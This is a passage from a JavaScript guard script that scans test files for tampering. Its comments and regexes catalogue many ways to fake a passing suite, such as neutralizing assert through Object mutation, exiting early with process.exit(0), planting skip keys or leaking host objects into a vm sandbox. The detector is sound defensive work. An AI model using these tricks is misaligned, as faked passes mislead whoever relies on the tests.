    scanTopLevelReturn(code);
    scanTopLevelReturn(decoded);
  }
  // Round-21 متوسط: Object mutation by adjacent
  // spelling — optional call (Object.assign?.(assert,
  // …), Object?.assign?.(…)), grouping parens
  // ((Object).assign, ((Object)).assign,
  // (Object.assign)(…)), a .call/.apply/.bind chain
  // (Object.assign.call(Object, assert, …),
  // Object.assign?.call(…), Object?.assign.call(…)),
  // an Object alias (const O = Object; O.assign(…))
  // and a destructured mutation function (const
  // { assign } = Object; assign(…), const
  // { defineProperty: dp } = Object; dp(opts, 'skip',
  // …)) — each neutralized assert / planted skip while
  // the three Object scans above required the bare
  // dotted name called directly. One parser reads every
  // such call head, resolves the effective arguments
  // through call/apply/bind, and judges the target:
  // assert or an alias, require('node:assert…'), a
  // container path holding assert, a skip/todo key, or
  // defineProperty's non-literal key. A legitimate
  // Object.assign({}, …) / O.assign({}, …) /
  // dp(el, 'value', …) target stays clean; mutation
  // data arriving non-literally stays inside the
  // documented dataflow bound.
  // Round-22 متوسط: the bracketed global start
  // (globalThis['Object'].assign(assert, …),
  // global['Obj' + 'ect'].defineProperty(opts, 'skip',
  // …), globalThis[`Obj${'ect'}`].assign(…), aliased
  // and destructured forms in the fixpoint above), the
  // wrapped receiver ([Object][0].assign(…),
  // (0,Object).assign(…), [assign][0](…)), a wrapped
  // target (Object.assign((0,assert), …)), and a
  // SECOND call/apply/bind link
  // (Object.assign.call.call(Object.assign, Object,
  // assert, …), apply.call / bind.call / call.apply
  // kin, destructured assign.call.call(…)) — the chain
  // is now simulated link by link instead of read as
  // one optional suffix, so each link's receiver and
  // arguments resolve exactly as the runtime resolves
  // them. globalThis['Object'].assign({}, …) and
  // .keys(…) stay clean: the target is judged, the
  // start is not banned.
  {
    const objNames = [...objectAliases].map(escName).join('|');
    const kindPat =
      '(defineProperty|defineProperties|assign)';
    const heads = [];
    const memberRe = new RegExp(
      wrapName('\\b(?:' + objNames + ')\\b') +
      '\\s*(?:\\?\\.\\s*|\\.\\s*)(?:\\(\\s*)*' +
      kindPat + '\\b', 'g');
    for (const m of code.matchAll(memberRe)) {
      heads.push({
        index: m.index, kind: m[1],
        end: m.index + m[0].length
      });
    }
    const globalMemberRe = new RegExp(
      wrapName('\\b(?:globalThis|global)\\b') +
      '\\s*(?:\\?\\.)?\\s*\\[\\s*(?:\\s|\\+|\\(|\\)|\\$\\{(?:[^{}]|\\{[^{}]*\\})*\\})+\\]' +
      '\\s*(?:\\)\\s*)*(?:\\?\\.\\s*|\\.\\s*)(?:\\(\\s*)*' +
      kindPat + '\\b', 'g');
    for (const m of code.matchAll(globalMemberRe)) {
      if (literalKeyMatches(
            source.slice(m.index, m.index + m[0].length),
            'Object')) {
        heads.push({
          index: m.index, kind: m[1],
          end: m.index + m[0].length
        });
      }
    }
    const fnNames = [...objectFnAliases.keys()];
    if (fnNames.length > 0) {
      const fnRe = new RegExp(
        '(?<![\\w$.])' +
        wrapName('\\b(?:' +
          fnNames.map(escName).join('|') + ')\\b'), 'g');
      for (const m of code.matchAll(fnRe)) {
        const fnName = m[0]
          .match(/[A-Za-z_$][\w$]*/g)
          .find((tok) => objectFnAliases.has(tok));
        if (fnName) {
          heads.push({
            index: m.index,
            kind: objectFnAliases.get(fnName),
            end: m.index + m[0].length
          });
        }
      }
    }
    // Argument split keeping blanked literal arguments:
    // splitTopLevel drops them, which would shift
    // defineProperty's key/descriptor positions.
    const argList = (open) => {
      const close = balancedEnd(code, open);
      const text = code.slice(open + 1, close);
      const args = [];
      let depth = 0;
      let start = 0;
      for (let i = 0; i < text.length; i++) {
        const c = text[i];
        if (c === '(' || c === '[' || c === '{') depth++;
        else if (c === ')' || c === ']' || c === '}') depth--;
        else if (c === ',' && depth === 0) {
          args.push({ text: text.slice(start, i),
            at: open + 1 + start });
          start = i + 1;
        }
      }
      args.push({ text: text.slice(start),
        at: open + 1 + start });
      return {
        close,
        args: args.length === 1 && args[0].text.trim() === ''
          ? [] : args
      };
    };
    // Classify an argument expression as a function
    // value the chain simulation can invoke: a mutation
    // function (Object.assign / O.defineProperty /
    // globalThis['Object'].assign / a destructured
    // name, wrapped or not), or a generic
    // Function.prototype call/apply/bind reached by
    // member access on one (Object.assign.call kin).
    // Anything else is unknown — mutation data arriving
    // non-literally stays inside the documented
    // dataflow bound.
    const classifyFnArg = (arg) => {
      if (!arg) return null;
      const text = arg.text.trim();
      const at = arg.at +
        (arg.text.length - arg.text.trimStart().length);
      const suffix =
        /^([\s\S]*\S)\s*(?:\?\.\s*|\.\s*)(call|apply|bind)\b\s*(?:\)\s*)*$/
          .exec(text);
      if (suffix) {
        const base = classifyFnArg({
          text: suffix[1], at
        });
        return base
          ? { t: 'generic', method: suffix[2] } : null;
      }
      const member = new RegExp(
        '^' + wrapName('\\b(?:' + objNames + ')\\b') +
        '\\s*(?:\\?\\.\\s*|\\.\\s*)(?:\\(\\s*)*' +
        kindPat + '\\b\\s*(?:\\)\\s*)*$').exec(text);
      if (member) return { t: 'mut', kind: member[1] };
      const globalMember = new RegExp(
        '^' + wrapName('\\b(?:globalThis|global)\\b') +
        '\\s*(?:\\?\\.)?\\s*\\[\\s*(?:\\s|\\+|\\(|\\)|\\$\\{(?:[^{}]|\\{[^{}]*\\})*\\})+\\]' +
        '\\s*(?:\\)\\s*)*(?:\\?\\.\\s*|\\.\\s*)(?:\\(\\s*)*' +
        kindPat + '\\b\\s*(?:\\)\\s*)*$').exec(text);
      if (globalMember && literalKeyMatches(
            source.slice(at, at + text.length), 'Object')) {
        return { t: 'mut', kind: globalMember[1] };
      }
      for (const [fnName, kind] of objectFnAliases) {
        if (new RegExp(
              '^' + wrapName('\\b' + escName(fnName) +
                '\\b') + '$').test(text)) {
          return { t: 'mut', kind };
        }
      }
      return null;
    };
    // Invoke an abstract function value exactly as the
    // runtime would: a mutation function terminates
    // with its effective arguments; a generic
    // call/apply re-invokes its receiver with the
    // this-argument classified from the argument list
    // (Object.assign.call.call(Object.assign, Object,
    // assert, …) resolves to assign(assert, …)); a
    // generic bind returns a bound value carrying its
    // preset arguments, invoked by a later link or
    // judged on its preset alone, as the round-21
    // single-link bind was.
    const invokeFn = (value, thisValue, args, depth) => {
      if (!value || depth > 8) return {};
      if (value.t === 'mut') {
        return { terminal: true, kind: value.kind, args };
      }
      if (value.t === 'bound') {
        return invokeFn(value.target, value.thisValue,
          value.preset.concat(args), depth + 1);
      }
      if (!thisValue) return {};
      if (value.method === 'call') {
        return invokeFn(thisValue, classifyFnArg(args[0]),
          args.slice(1), depth + 1);
      }
      if (value.method === 'apply') {
        const arr = args[1];
        if (!arr || !/^[\s(]*\[/.test(arr.text)) return {};
        const elements = argList(
          arr.at + arr.text.indexOf('[')).args;
        return invokeFn(thisValue, classifyFnArg(args[0]),
          elements, depth + 1);
      }
      return {
        value: {
          t: 'bound', target: thisValue,
          thisValue: classifyFnArg(args[0]),
          preset: args.slice(1)
        }
      };
    };
    for (const head of heads) {
      let value = { t: 'mut', kind: head.kind };
      let receiver = null;
      let pos = head.end;
      let effective = null;
      let effectiveKind = head.kind;
      let callEnd = head.end;
      for (let step = 0; step < 16; step++) {
        const rest = code.slice(pos);
        const member =
          /^\s*(?:\)\s*)*(?:\?\.\s*|\.\s*)(call|apply|bind)\b/
            .exec(rest);
        if (member) {
          receiver = value;
          value = { t: 'generic', method: member[1] };
          pos += member[0].length;
          continue;
        }
        const invoke =
          /^\s*(?:\)\s*)*(?:\?\.\s*)?\(/.exec(rest);
        if (!invoke) break;
        const open = pos + invoke[0].length - 1;
        const { close, args } = argList(open);
        pos = close + 1;
        callEnd = close;
        const result = invokeFn(value, receiver, args, 0);
        receiver = null;
        if (result.terminal) {
          effective = result.args;
          effectiveKind = result.kind;
          break;
        }
        if (!result.value) break;
        value = result.value;
      }
      if (!effective && value.t === 'bound') {
        // Bound but never invoked in this expression:
        // judge the preset it would mutate with.
        const result = invokeFn(value, null, [], 0);
        if (result.terminal) {
          effective = result.args;
          effectiveKind = result.kind;
        }
      }
      if (!effective || effective.length === 0) continue;
      const segmentCode = code.slice(head.index, callEnd + 1);
      const bodies = literalBodies(
        source.slice(head.index, callEnd + 1));
      const target = effective[0];
      const targetCode = target.text.trim();
      const targetAt = target.at +
        (target.text.length - target.text.trimStart().length);
      let bad = null;
      if (/\b(?:skip|todo)\s*:/.test(segmentCode) ||
          bodies.some((b) => ['skip', 'todo'].includes(b)) ||
          ['skip', 'todo'].includes(bodies.join('')) ||
          bodies.some((b) =>
            templateCouldSpell(b, ['skip', 'todo']))) {
        bad = 'options object mutated with a skip/todo ' +
          'key (round-21/22 Object spelling)';
      }
      for (const alias of assertAliases) {
        if (new RegExp('^' +
              wrapName('\\b' + escName(alias) + '\\b'))
            .test(targetCode)) {
          bad = 'assert neutralized via Object mutation ' +
            '(round-21/22 spelling, ' + alias + ')';
        }
      }
      // Round-30 مشتبه راكب: neutralizing
      // process.exit by the same Object mutation —
      // Object.defineProperty(process, 'exit',
      // {value: () => {}}) and Object.assign
      // (process, {exit: () => {}}) passed while
      // their assert twins and Reflect.set(process,
      // 'exit', …) flagged. Judged by the exit key
      // on the exact process target, so an assign
      // onto process.env or a harmless key stays
      // clean.
      const exitKey = (() => {
        if (effectiveKind === 'defineProperty' &&
            effective[1]) {
          const keyAt = effective[1].at;
          const bodies = literalBodies(source.slice(
            keyAt, keyAt + effective[1].text.length));
          return ['exit', 'kill', 'abort', 'exitCode']
            .includes(bodies.join(''));
        }
        const segmentSource = source.slice(
          head.index, callEnd + 1);
        return /\b(?:exit|kill|abort|exitCode)\s*(?::|\()/
            .test(segmentCode) ||
          /[{,]\s*['"`](?:exit|kill|abort|exitCode)['"`]\s*:/
            .test(segmentSource) ||
          /\[\s*['"`](?:exit|kill|abort|exitCode)['"`]\s*\]\s*:/
            .test(segmentSource) ||
          /\bget\s+(?:exit|kill|abort|exitCode)\s*\(/
            .test(segmentCode);
      })();
      if (exitKey) {
        for (const alias of processAliases) {
          if (new RegExp('^' +
                wrapName('\\b' + escName(alias) +
                  '\\b') + '$').test(targetCode)) {
            bad = 'process.exit neutralized via ' +
              'Object mutation (round-30 spelling, ' +
              alias + ')';
          }
        }
      }
      const reqHead =
        /^(?:\[\s*require\s*\]\s*\[\s*0\s*\]|\(\s*0\s*,\s*require\s*\)|(?:\(\s*)*(?:module\s*(?:\?\.\s*|\.\s*))?require\b\s*(?:\)\s*)*)\s*(?:\?\.\s*)?\(/
          .exec(targetCode);
      if (reqHead) {
        const info = requireCallModule(code, source,
          targetAt + targetCode.lastIndexOf('require'));
        if (info && ['node:assert', 'node:assert/strict',
            'assert'].includes(info.mod)) {
          bad = 'assert neutralized via Object mutation ' +
            'of require (round-21/22 spelling)';
        }
        if (exitKey && info &&
            ['node:process', 'process']
              .includes(info.mod)) {
          bad = 'process.exit neutralized via Object ' +
            'mutation of require (round-30 spelling)';
        }
      }
      const member = canonicalMemberPath(targetCode + ';',
        source.slice(targetAt,
          targetAt + targetCode.length) + ';');
      if (member) {
        const paths = containerPaths.get(member.root);
        const found = paths &&
          paths.get(JSON.stringify(member.segments));
        if (found && found.family === 'assert') {
          bad = 'assert neutralized through container ' +
            'via Object mutation (round-21/22 spelling)';
        }
        if (exitKey && found &&
            found.family === 'process') {
          bad = 'process.exit neutralized through ' +
            'container via Object mutation ' +
            '(round-30 spelling)';
        }
      }
      if (effectiveKind === 'defineProperty' &&
          effective[1] &&
          !/^(?:\+|\s|\(|\))*$/
            .test(effective[1].text.trim())) {
        bad = 'Object.defineProperty with a non-literal ' +
          'key (round-21/22 spelling)';
      }
      if (bad) {
        pushOnce('round21-object-' + head.index, bad);
      }
    }
  }
  // Round-21 متوسط: globalThis['process'].exit(0) and
  // kin (global, composite 'pro' + 'cess', optional
  // member, bracketed exit, exitCode assignment, a
  // computed bracket) — the dotted global spelling was
  // caught through the bare process name inside it,
  // the bracketed key is blanked. A platform/env read
  // through the same receiver stays clean. Round-22
  // متوسط: a template-interpolated key
  // (globalThis[`pro${'cess'}`].exit(0)) and a wrapped
  // global receiver are the same start.
  for (const m of code.matchAll(new RegExp(
      wrapName('\\b(?:globalThis|global)\\b') +
      '\\s*(?:\\?\\.)?\\s*\\[\\s*(?:\\s|\\+|\\(|\\)|\\$\\{(?:[^{}]|\\{[^{}]*\\})*\\})+\\]',
      'g'))) {
    if (!literalKeyMatches(
          source.slice(m.index, m.index + m[0].length),
          'process')) {
      continue;
    }
    const after = code.slice(m.index + m[0].length);
    const bracketAfter =
      /^\s*(?:\)\s*)*(?:\?\.)?\s*\[\s*(?:\s|\+|\(|\)|\$\{(?:[^{}]|\{[^{}]*\})*\})+\]/
        .exec(after);
    const bracketSegment = bracketAfter
      ? source.slice(m.index + m[0].length,
          m.index + m[0].length + bracketAfter[0].length)
      : null;
    const bracketKey = bracketSegment
      ? literalPartsValue(bracketSegment) : null;
    if (/^\s*(?:\)\s*)*(?:\?\.\s*|\.\s*)(?:exit|kill|abort)\b/
          .test(after) ||
        /^\s*(?:\)\s*)*(?:\?\.\s*|\.\s*)exitCode(?:\s*\))*\s*=(?![=>])/
          .test(after) ||
        ['exit', 'kill', 'abort'].includes(bracketKey) ||
        (bracketSegment &&
         ['exit', 'kill', 'abort'].some((word) =>
           literalKeyMatches(bracketSegment, word))) ||
        (bracketKey === 'exitCode' &&
         /^\s*(?:\)\s*)*=(?![=>])/.test(
           after.slice(bracketAfter[0].length))) ||
        /^\s*(?:\)\s*)*(?:\?\.)?\s*\[\s*[^\]\s]/
          .test(after)) {
      push("process.exit/kill/abort via " +
        "globalThis['process'] in a test file");
    }
  }
  // Round-20 متوسط: require?.('node:assert').ok = …
  // neutralized the shared assert while every require
  // scan below required require( — the optional call
  // has no reviewed use in tests/, so it is banned
  // whole (any module) instead of teaching each module
  // pin a second spelling. Strings/comments are
  // blanked, so prose naming it stays clean; the
  // decoded copy catches an escaped identifier.
  if (/\brequire\s*\?\.\s*\(/.test(code) ||
      /\brequire\s*\?\.\s*\(/.test(decoded)) {
    push('optional require?.( call in a test file');
  }
  // Round-21 متوسط: the adjacent require spellings —
  // (require)('node:assert'), (require)?.(…),
  // require.call(null, 'node:assert') and
  // module['require'](…) — plus a require alias bound
  // above (const r = require; r(…) / r?.(…), const
  // { require: r } = module; r(…)). None has a reviewed
  // use in tests/, so each is banned whole like
  // require?.( instead of teaching every module pin a
  // second spelling. Round-22 متوسط: the array/comma
  // wraps ([require][0]('node:process').exit(0),
  // (0,require)('node:assert').ok = …,
  // [require][0].call(…)) are banned whole the same
  // way, and module['require'] reads a wrapped module
  // receiver and a template key.
  if (new RegExp(wrapNameStrict('\\brequire\\b') +
        '\\s*(?:\\?\\.\\s*)?\\(').test(code) ||
      new RegExp(wrapNameStrict('\\brequire\\b') +
        '\\s*(?:\\?\\.\\s*)?\\(').test(decoded)) {
    push('wrapped (require)(…) call in a test file');
  }
  if (new RegExp(wrapName('\\brequire\\b') +
        '\\s*(?:\\?\\.\\s*|\\.\\s*)(?:call|apply|bind)\\b')
        .test(code) ||
      new RegExp(wrapName('\\brequire\\b') +
        '\\s*(?:\\?\\.\\s*|\\.\\s*)(?:call|apply|bind)\\b')
        .test(decoded)) {
    push('require.call/apply/bind in a test file');
  }
  for (const m of code.matchAll(new RegExp(
      wrapName('\\bmodule\\b') +
      '\\s*(?:\\?\\.)?\\s*\\[\\s*(?:\\s|\\+|\\(|\\)|\\$\\{(?:[^{}]|\\{[^{}]*\\})*\\})+\\]',
      'g'))) {
    if (literalKeyMatches(
          source.slice(m.index, m.index + m[0].length),
          'require')) {
      push("module['require'] access in a test file");
    }
  }
  // require('node:assert/strict').ok = … and kin: the
  // module name is blanked in stripped code, so the
  // receiver shape is found there and the module read
  // back from the source segment. Round-17: composite
  // require('node:' + 'assert/strict').ok = … likewise.
  for (const m of code.matchAll(
      /\brequire\s*\((?:\s|\+)*\)\s*(?:\)\s*)*(?:\s*\.\s*[A-Za-z_$][\w$]*|\s*\[[^\]]*\])+(?:\s*\))*\s*(?:=(?![=>])|\+=|\|\|=|&&=|\?\?=)/g)) {
    const info = requireCallModule(code, source, m.index);
    if (info && ['node:assert', 'node:assert/strict', 'assert']
        .includes(info.mod)) {
      push('assert neutralized via require member assignment');
    }
  }
  for (const m of code.matchAll(
      /\bObject\s*(?:\?\.|\.)\s*(?:defineProperty|defineProperties|assign)\s*\(\s*require\s*\(/g)) {
    const info = requireCallModule(code, source,
      m.index + m[0].lastIndexOf('require'));
    if (info && ['node:assert', 'node:assert/strict', 'assert']
        .includes(info.mod)) {
      push('assert neutralized via Object mutation of require');
    }
  }
  for (const m of decoded.matchAll(/\bassert\s*=(?![=>])/g)) {
    const before = decoded.slice(
      Math.max(0, m.index - 12), m.index);
    if (!/(?:const|let|var)\s+$/.test(before)) {
      push('assert binding reassigned');
    }
  }
  // Round-16 متوسط CI 6: process.exit/kill/abort through
  // any alias the fixpoint resolved, a parenthesized or
  // [process][0] receiver, exitCode assignment, or a
  // computed bracket access on the alias. Reviewed
  // process uses are env/platform/argv/execPath reads.
  // Round-20 متوسط: process?.exit/kill/abort (direct,
  // aliased, and through a container above) exited 0
  // before any test while the member pattern demanded
  // a second dot after ?. — the member accepts the
  // optional spelling in all three places now.
  // Round-22 متوسط: the full wrap set on the receiver
  // (((process)).exit(0), ((process)).kill(…),
  // (0,process).abort(), ((process)).exitCode = 0,
  // ((p))[k](0)); a wrapped platform/env read
  // (((process)).platform) stays clean.
  for (const alias of processAliases) {
    const esc = escName(alias);
    const receiver = wrapName('\\b' + esc + '\\b');
    // Round-24 متوسط: both copies, as in the assert
    // scan above — [process]['0'].exit(0) unwraps
    // only where the source literal key is read back.
    const anyCopy = (re) => re.test(code) || re.test(decoded);
    if (anyCopy(new RegExp(receiver +
          '\\s*(?:\\?\\.\\s*|\\.\\s*)(?:exit|kill|abort)\\b')) ||
        anyCopy(new RegExp(receiver +
          '\\s*(?:\\?\\.\\s*|\\.\\s*)exitCode' +
          '(?:\\s*\\))*\\s*=(?![=>])')) ||
        anyCopy(new RegExp(receiver +
          '\\s*(?:\\?\\.)?\\s*\\[\\s*[^\\]\\s]'))) {
      push('process.exit/kill/abort in a test file (' +
        alias + ')');
    }
    for (const m of code.matchAll(new RegExp(
        receiver +
        '\\s*(?:\\?\\.)?\\s*\\[(?:\\s|\\+|\\(|\\)|\\$\\{(?:[^{}]|\\{[^{}]*\\})*\\})*\\]', 'g'))) {
      const segment = source.slice(
        m.index, m.index + m[0].length);
      const bodies = literalBodies(segment);
      const key = literalPartsValue(segment);
      // Round-17: process[`ex${'it'}`](0) and the
      // exitCode template/concat spellings.
      if (['exit', 'kill', 'abort'].includes(key) ||
          bodies.some((b) => templateCouldSpell(b,
            ['exit', 'kill', 'abort'])) ||
          ((key === 'exitCode' ||
            bodies.some((b) =>
              templateCouldSpell(b, ['exitCode']))) &&
           /^\s*(?:\)\s*)*=(?![=>])/.test(
             code.slice(m.index + m[0].length)))) {
        push("process['" + key + "'] in a test file");
      }
    }
  }
  for (const m of code.matchAll(
      /\brequire\s*\((?:\s|\+)*\)\s*(?:\)\s*)*(?:(?:\?\.|\.)\s*(?:exit|kill|abort)\b|(?:\?\.)?\s*\[)/g)) {
    const info = requireCallModule(code, source, m.index);
    if (info && ['node:process', 'process'].includes(info.mod)) {
      push('process.exit/kill/abort via require in a test file');
    }
  }
  // Round-16 متوسط CI 4: assert enters a file in exactly
  // the reviewed spellings — const assert =
  // require('node:assert'); or …('node:assert/strict');
  // (the two forms the suite uses) — and no other
  // declaration may take the name: a fake
  // const assert = { ok() {} } at a file head counted
  // every assertion below it while asserting nothing.
  const reviewedAssertImports = [
    "const assert = require('node:assert');",
    "const assert = require('node:assert/strict');"
  ];
  for (const m of code.matchAll(
      /\b(?:const|let|var)\s+assert\b/g)) {
    if (!reviewedAssertImports.some((spelling) =>
        source.startsWith(spelling, m.index))) {
      push('assert declared outside the reviewed ' +
        'node:assert import');
    }
  }
  // An escaped-identifier declaration is invisible in
  // stripped code at a usable offset; count declarations
  // in the decoded copy against reviewed imports.
  const assertDeclCount =
    (decoded.match(/\b(?:const|let|var)\s+assert\b/g) ||
     []).length;
  const reviewedAssertCount = reviewedAssertImports
    .reduce((n, spelling) =>
      n + source.split(spelling).length - 1, 0);
  if (assertDeclCount > reviewedAssertCount &&
      !problems.some((p) =>
        p.includes('assert declared outside'))) {
    push('assert declared outside the reviewed ' +
      'node:assert import (escaped identifier)');
  }
  if (/\bfunction\s*\*?\s*assert\b/.test(decoded) ||
      /\bclass\s+assert\b/.test(decoded) ||
      /^\s*import\b[^\n]*\bassert\b/m.test(decoded) ||
      /\bassert\s*=>/.test(decoded) ||
      /\([^)]*\bassert\b[^)]*\)\s*=>/.test(decoded) ||
      /\bfunction\s*(?:[A-Za-z_$][\w$]*)?\s*\([^)]*\bassert\b/
        .test(decoded) ||
      /\bcatch\s*\(\s*assert\b/.test(decoded)) {
    push('assert declared as a function/class/import/' +
      'parameter outside the reviewed import');
  }
  // Round-17 متوسط CI 1/2: every require argument is
  // read composite in every module pin below, and a
  // non-literal argument is dynamic indirection
  // (require('node:' + x), require(m)) — no reviewed
  // use exists; every suite require is a plain literal.
  for (const m of code.matchAll(/\brequire\s*\(/g)) {
    if (!requireCallModule(code, source, m.index)) {
      push('require with a non-literal argument in a ' +
        'test file');
      break;
    }
  }
  for (const m of code.matchAll(/\brequire\s*\(/g)) {
    const info = requireCallModule(code, source, m.index);
    const mod = info && info.mod;
    if (!['assert', 'node:assert', 'node:assert/strict']
        .includes(mod) &&
        !(mod && mod.startsWith('node:assert/'))) {
      continue;
    }
    const before = code.slice(Math.max(0, m.index - 24), m.index);
    if (!/const assert = $/.test(before) ||
        code[info.end] !== ';' ||
        !["require('node:assert')",
          "require('node:assert/strict')"].includes(
          source.slice(m.index, info.end))) {
      push('node:assert imported outside the reviewed ' +
        'const assert = require(…) spelling');
    }
  }
  // Round-16 متوسط CI 7: node:vm is pinned to its
  // reviewed file+form list — const vm =
  // require('node:vm'); plus vm.createContext(…) /
  // vm.runInContext(…) calls, in exactly the fourteen
  // files that use it today (logic, round4-settings,
  // round5-js, round6-settings, round7-js, round8-js,
  // round9-js, round10-js, round11-settings,
  // round11-widget, round12-js, round13-settings,
  // round13-widget, round14-widget). Extracting a
  // member, aliasing or destructuring the module, a
  // bracket access, or use in any other file is
  // unreviewed; runInThisContext kin are banned above.
  const vmReviewedFiles = new Set([
    'logic.test.js', 'round4-settings.test.js',
    'round5-js.test.js', 'round6-settings.test.js',
    'round7-js.test.js', 'round8-js.test.js',
    'round9-js.test.js', 'round10-js.test.js',
    'round11-settings.test.js', 'round11-widget.test.js',
    'round12-js.test.js', 'round13-settings.test.js',
    'round13-widget.test.js', 'round14-widget.test.js',
    'round16-contracts.test.js'
  ]);
  let vmUsed = false;
  for (const m of code.matchAll(/\brequire\s*\(/g)) {
    const info = requireCallModule(code, source, m.index);
    const mod = info && info.mod;
    if (!['vm', 'node:vm'].includes(mod)) continue;
    vmUsed = true;
    const before = code.slice(Math.max(0, m.index - 24), m.index);
    if (!/const vm = $/.test(before) ||
        code[info.end] !== ';' ||
        source.slice(m.index, info.end) !==
          "require('node:vm')") {
      push('node:vm imported outside the reviewed ' +
        "const vm = require('node:vm'); spelling");
    }
  }
  for (const m of decoded.matchAll(
      /\bvm\s*(?:\?\.)?\s*\.\s*([A-Za-z_$][\w$]*)/g)) {
    vmUsed = true;
    if (!['createContext', 'runInContext'].includes(m[1]) ||
        !/^\s*\(/.test(decoded.slice(m.index + m[0].length))) {
      push('node:vm used outside the reviewed ' +
        'vm.createContext/vm.runInContext calls (' +
        m[1] + ')');
    }
  }
  if (/\bvm\s*(?:\?\.)?\s*\[/.test(decoded)) {
    vmUsed = true;
    push('node:vm bracket access');
  }
  for (const m of decoded.matchAll(/\bvm\b/g)) {
    const before = decoded.slice(
      Math.max(0, m.index - 12), m.index);
    const after = decoded.slice(m.index + 2);
    const isDeclaration = /(?:const|let|var)\s+$/.test(before) &&
      /^\s*=\s*require\s*\(/.test(after);
    const isMember = /^\s*(?:\?\.)?\s*(?:\.|\[)/.test(after);
    if (!isDeclaration && !isMember) {
      vmUsed = true;
      push('node:vm referenced outside the reviewed forms');
      break;
    }
  }
  if (vmUsed && !vmReviewedFiles.has(name)) {
    push('node:vm used in a file outside the reviewed ' +
      'vm file list');
  }
  // Round-17 متوسط CI 1: the reviewed vm context must
  // not carry host test/assert/process (or require/
  // global/Buffer kin, an alias of assert/process, an
  // exit-bound name, or a container holding one) —
  // vm.createContext({ test }) + runInContext made the
  // reviewed evaluator a full eval. Checked in the
  // createContext arguments, the runInContext context/
  // options arguments, the object literal a context
  // name is defined with, and member plantings onto a
  // context name (sandbox.test = test). Reviewed
  // sandboxes pass DOM mocks and src modules only.
  {
    const hostNames = new Set([
      'test', 'it', 'describe', 'suite', 'assert',
      'process', 'require', 'module', 'exports',
      'global', 'globalThis', 'Buffer', '__dirname',
      '__filename', 'vm',
      ...assertAliases, ...processAliases, ...exitBound,
      ...containerPaths.keys()
    ]);
    // Identifier tokens in a code span that are values,
    // not property names or object keys.
    const hostInSpan = (span) => {
      for (const tok of span.matchAll(
          /[A-Za-z_$][\w$]*/g)) {
        if (!hostNames.has(tok[0])) continue;
        const before = span.slice(0, tok.index).trimEnd();
        const after = span.slice(tok.index + tok[0].length)
          .trimStart();
        if (before.endsWith('.')) continue;
        if (after.startsWith(':') &&
            (before.endsWith('{') || before.endsWith(','))) {
          continue; // object key, not the host value
        }
        return tok[0];
      }
      return null;
    };
    const contextNames = new Set();
    for (const m of decoded.matchAll(
        /\bvm\s*\.\s*(createContext|runInContext)\s*\(/g)) {
      const open = m.index + m[0].length - 1;
      const close = balancedEnd(decoded, open);
      // Split keeping blanked-out arguments: the code
      // string of runInContext('…', ctx) is spaces in
      // stripped code and must not shift the context
      // into the unchecked first slot.
      const args = [];
      {
        const text = decoded.slice(open + 1, close);
        let depth = 0;
        let start = 0;
        for (let i = 0; i < text.length; i++) {
          const ch = text[i];
          if (ch === '(' || ch === '[' || ch === '{') depth++;
          else if (ch === ')' || ch === ']' || ch === '}') {
            depth--;
          } else if (ch === ',' && depth === 0) {
            args.push({ text: text.slice(start, i) });
            start = i + 1;
          }
        }
        args.push({ text: text.slice(start) });
      }
      const checked = m[1] === 'createContext'
        ? args : args.slice(1);
      for (const arg of checked) {
        const host = hostInSpan(arg.text);
        if (host) {
          push('vm.' + m[1] + ' context carries host ' +
            host + ' — the reviewed vm forms run src ' +
            'code in a DOM sandbox, not host test/' +
            'assert/process');
        }
        // Round-22 متوسط: a wrapped context name
        // (vm.createContext(((sandbox)))) names the
        // same context for the planting scan below.
        const named = new RegExp(
          '^\\s*' + wrapName('([A-Za-z_$][\\w$]*)') +
          '((?:\\s*\\.\\s*[A-Za-z_$][\\w$]*)*)' +
          '\\s*(?:\\)\\s*)*$').exec(arg.text);
        if (named) {
          const root = named.slice(1, -1)
            .find((g) => g !== undefined);
          if (root) contextNames.add(root);
          const props = [...named[named.length - 1]
            .matchAll(/[A-Za-z_$][\w$]*/g)]
            .map((p) => p[0]);
          if (props.length > 0) {
            contextNames.add(props[props.length - 1]);
          }
        }
      }
    }
    for (const ctxName of contextNames) {
      const esc = escName(ctxName);
      // const sandbox = { test, … } definition literal.
      for (const m of decoded.matchAll(new RegExp(
          '\\b(?:const|let|var)\\s+' + esc +
          '\\s*=\\s*\\{', 'g'))) {
        const open = m.index + m[0].length - 1;
        const host = hostInSpan(decoded.slice(
          open, balancedEnd(decoded, open) + 1));
        if (host) {
          push('vm context ' + ctxName + ' is defined ' +
            'carrying host ' + host);
        }
      }
      // sandbox.test = test / sandbox['x'] = assert kin.
      // Round-22 متوسط: a wrapped receiver plants the
      // same host (((sandbox)).x = assert,
      // [sandbox][0].x = assert, (0,sandbox).x =
      // assert); ((sandbox)).x = 1 stays clean.
      for (const m of decoded.matchAll(new RegExp(
          wrapName('\\b' + esc + '\\b') +
          '\\s*(?:\\.\\s*[A-Za-z_$][\\w$]*|\\[[^\\]]*\\])' +
          '\\s*=(?![=>])', 'g'))) {
        const rhs = decoded.slice(
          m.index + m[0].length, m.index + m[0].length + 120);
        const host = hostInSpan(
          rhs.split(/;|\n/)[0]);
        if (host) {
          push('vm context ' + ctxName + ' is planted ' +
            'with host ' + host);
        }
      }
    }
  }
  // The test function enters a file in exactly one
  // spelling: const test = require('node:test'); — every
  // alias root (const tt = require('node:test').test,
  // destructuring, renaming) is unreviewed. Strings and
  // comments are blanked, so synthetic spellings inside
  // this gate do not flag themselves; the module name is
  // read back from the source segment.
  for (const m of code.matchAll(/\brequire\s*\(/g)) {
    const info = requireCallModule(code, source, m.index);
    if (!info || info.mod !== 'node:test') continue;
    const before = code.slice(Math.max(0, m.index - 24), m.index);
    if (!/const test = $/.test(before) ||
        code[info.end] !== ';' ||
        source.slice(m.index, info.end) !==
          "require('node:test')") {
      push("node:test imported outside the reviewed " +
        "const test = require('node:test'); spelling");
    }
  }
  if (/^\s*import\b[^\n]*\bfrom\s*$/m.test(code) &&
      source.includes('node:test')) {
    // ESM import of node:test (any alias) is unreviewed;
    // the suite is CommonJS with the spelling above.
    for (const m of code.matchAll(/^\s*import\b[^\n]*$/gm)) {
      const segment = source.slice(m.index, m.index + m[0].length);
      if (segment.includes('node:test')) {
        push('ESM node:test import');
      }
    }
  }
  // The one reviewed runtime skip, position-exact: every
  // t.skip( call in stripped code must BE the allowed
  // spelling at that offset in the source. Planting the
  // spelling in a comment or a string no longer counts,
  // and the guard must be a real assert.fail('bash
  // missing under CI…') call in code under a
  // process.env.CI check, not the phrase in prose.
  const skipCalls = [...code.matchAll(
    /\bt\s*(?:\?\.|\.)\s*skip\s*\(/g)];
